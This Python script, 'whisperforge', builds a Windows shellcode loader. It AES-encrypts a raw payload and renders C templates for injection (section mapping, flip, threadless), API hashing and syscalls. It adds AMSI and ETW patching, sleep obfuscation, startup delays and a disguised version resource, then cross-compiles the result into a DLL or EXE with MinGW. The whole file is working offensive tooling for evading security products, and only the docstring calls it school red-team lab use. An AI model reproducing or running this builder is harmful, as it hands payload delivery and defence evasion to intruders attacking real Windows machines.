#!/usr/bin/env python3
"""whisperforge — generate and cross-compile a WhisperLoader-style loader.

Authorized school red-team lab use only.
"""

import argparse
import hashlib
import os
import secrets
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import crypto
import hashes
import builder

TEMPLATE_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "templates")

BANNER = r"""
  __          __     _          __ _                          _
  \ \        / /    | |        / _(_)                        | |
   \ \  /\  / /_ _| | |_ _  __| |_ _ _ __  _ __ ___  ___  ___| |_
    \ \/  \/ / _` | | __| |/ /  _| | '_ \| '__/ _ \/ __|/ _ \ __|
     \  /\  / (_| | | |_|   <| | | | | | | | |  __/\__ \  __/ |_
      \/  \/  \__,_|  \__|_|\_\_| |_|_| |_|_|  \___||___/\___|\__|
            whisperforge :: whisperloader generator (lab use)
"""

TECHNIQUES = ("section", "flip", "threadless")


class BannerParser(argparse.ArgumentParser):
    def print_help(self, file=None):
        print(BANNER, file=file)
        super().print_help(file)


def build_arg_parser():
    p = BannerParser(prog="whisperforge", add_help=True,
                     description="Generate + cross-compile a WhisperLoader project.")
    p.add_argument("payload", help="path to raw shellcode .bin")
    p.add_argument("-o", "--output", default="./build", help="output dir (default ./build)")
    p.add_argument("--name", default="whisperloader", help="artifact base name")
    p.add_argument("--no-build", action="store_true", help="emit project only")
    p.add_argument("--exe", action="store_true", help="build console exe instead of DLL")
    p.add_argument("--technique", choices=TECHNIQUES, default="section")
    p.add_argument("--hash", choices=tuple(hashes.ALGOS), default="djb2")
    p.add_argument("--key", default=None, metavar="64HEX",
                   help="explicit 32-byte AES key (64 hex chars)")
    p.add_argument("--export", default="ServiceMain,DllInstall",
                   help="comma-separated DLL exports")
    p.add_argument("--sleep-obf", type=int, default=0, metavar="N",
                   help="Ekko sleep-obfuscation seconds (0 = off)")
    p.add_argument("--delay", type=int, default=0, metavar="N",
                   help="startup delay seconds (behavior-timing hardening)")
    p.add_argument("--etw-patch", action="store_true")
    p.add_argument("--amsi-patch", action="store_true")
    p.add_argument("--debug", action="store_true", help="OutputDebugString traces")
    p.add_argument("--debug-quiet", action="store_true",
                   help="with --debug: file trace only, no MessageBoxes/VEH")
    p.add_argument("--banner", action="store_true", help="print banner and exit")
    return p


def _load_template(fname):
    with open(os.path.join(TEMPLATE_DIR, fname), "r") as fh:
        return fh.read()


def main(argv=None):
    args = build_arg_parser().parse_args(argv)
    if args.banner:
        print(BANNER)
        return 0

    if args.export and not args.exe and not args.export.strip():
        print("[-] empty --export list", file=sys.stderr)
        return 2
    key = None
    if args.key is not None:
        try:
            key = bytes.fromhex(args.key)
        except ValueError:
            key = b""
        if len(key) != 32:
            print("[-] --key must be exactly 32 bytes of hex (64 hex chars)",
                  file=sys.stderr)
            return 2
    else:
        key = secrets.token_bytes(32)

    with open(args.payload, "rb") as fh:
        plain = fh.read()
    if not plain:
        print("[-] payload is empty", file=sys.stderr)
        return 2

    if args.key is not None:
        # reproducible build: fixed buildid (unused by runtime derivation
        # when WF_BUILDKEY is embedded) and fixed string XOR key
        build_id = hashlib.sha256(key).hexdigest()[:16]
    else:
        build_id = builder.new_build_id()
        # runtime derives the key from WF_SALT + buildid — must match exactly
        key = hashlib.sha256(builder.WF_SALT.encode() + build_id.encode()).digest()
    iv = crypto.derive_iv(key)
    ct = crypto.encrypt_payload(plain, key, iv)

    cfg = {
        "technique": args.technique,
        "etw_patch": 1 if args.etw_patch else 0,
        "amsi_patch": 1 if args.amsi_patch else 0,
        "is_exe": 1 if args.exe else 0,
        "debug_out": 1 if args.debug else 0,
        "debug_quiet": 1 if args.debug_quiet else 0,
        "sleep_obf_secs": args.sleep_obf,
        "delay_secs": args.delay,
        "deterministic": args.key is not None,
    }

    exports = [e.strip() for e in args.export.split(",") if e.strip()]
    lines = []
    for exp in exports:
        if exp == "ServiceMain":
            sig = "DWORD dwArgc, char** lpszArgv"
        else:
            sig = "void"
        lines.append(
            "__declspec(dllexport) void __stdcall %s(%s) { wf_run_once(); }"
            % (exp, sig)
        )
    export_funcs = "\n".join(lines)

    technique_file = {"section": "section_map.c",
                      "flip": "flip.c",
                      "threadless": "threadless.c"}[args.technique]

    files = {}
    for fname in ("runtime.h", "runtime.c", "main.c", "syscalls.h", "syscalls.c",
                  "aes.h", "aes.c", "sha256.h", "sha256.c",
                  "evasions.h", "evasions.c", technique_file):
        files[fname] = builder.render(_load_template(fname),
                                      EXPORT_FUNCS=export_funcs)

    tech_base = technique_file[:-2]
    files["config.h"] = builder.gen_config(cfg)
    files["hashes.h"] = hashes.emit_hash_defs(args.hash)
    files["strings.h"] = builder.gen_strings(cfg)
    files["payload.h"] = builder.gen_payload(ct, build_id, key)

    cross = "x86_64-w64-mingw32-"
    target = args.name + (".exe" if args.exe else ".dll")
    objs = " ".join(o + ".o" for o in
                    ("main", "runtime", "syscalls", "aes", "sha256",
                     "evasions", tech_base))
    cflags = ("-O2 -Wall -Wextra -masm=intel -fno-asynchronous-unwind-tables "
              "-fno-ident -fno-stack-protector -DHASH_ALGO=%d" % hashes.ALGOS[args.hash])
    ldflags = "-s"
    if args.debug:
        ldflags += " -luser32"   # static MessageBoxA ground-truth checkpoint
    if args.key is not None:
        ldflags += " -Wl,--no-insert-timestamp"
    if not args.exe:
        cflags += " -shared"
        ldflags += " -shared"
    else:
        ldflags += " -mwindows"   # no console window; I/O is file-based
    files["version.rc"] = builder.gen_version(
        args.name, target, args.exe,
        seed=hashlib.sha256((key + plain[:64])).hexdigest())
    files["Makefile"] = builder.render(
        _load_template("Makefile.in"),
        NAME=args.name, TARGET=target, CC=cross + "gcc", CFLAGS=cflags,
        LDFLAGS=ldflags, OBJS=objs, RES="version.res",
        WINDRES=cross + "windres")

    out_dir = os.path.abspath(args.output)
    builder.write_project(out_dir, files)
    print("[+] project written to %s (%s, technique=%s, hash=%s)"
          % (out_dir, "exe" if args.exe else "dll",
             args.technique, args.hash))
    print("    build id: %s" % build_id)

    if args.no_build:
        return 0
    artifact, err = builder.build(out_dir, cross, args.name, args.exe)
    if err:
        print("[-] " + err, file=sys.stderr)
        return 1
    builder.report_artifact(artifact)
    return 0


if __name__ == "__main__":
    sys.exit(main())
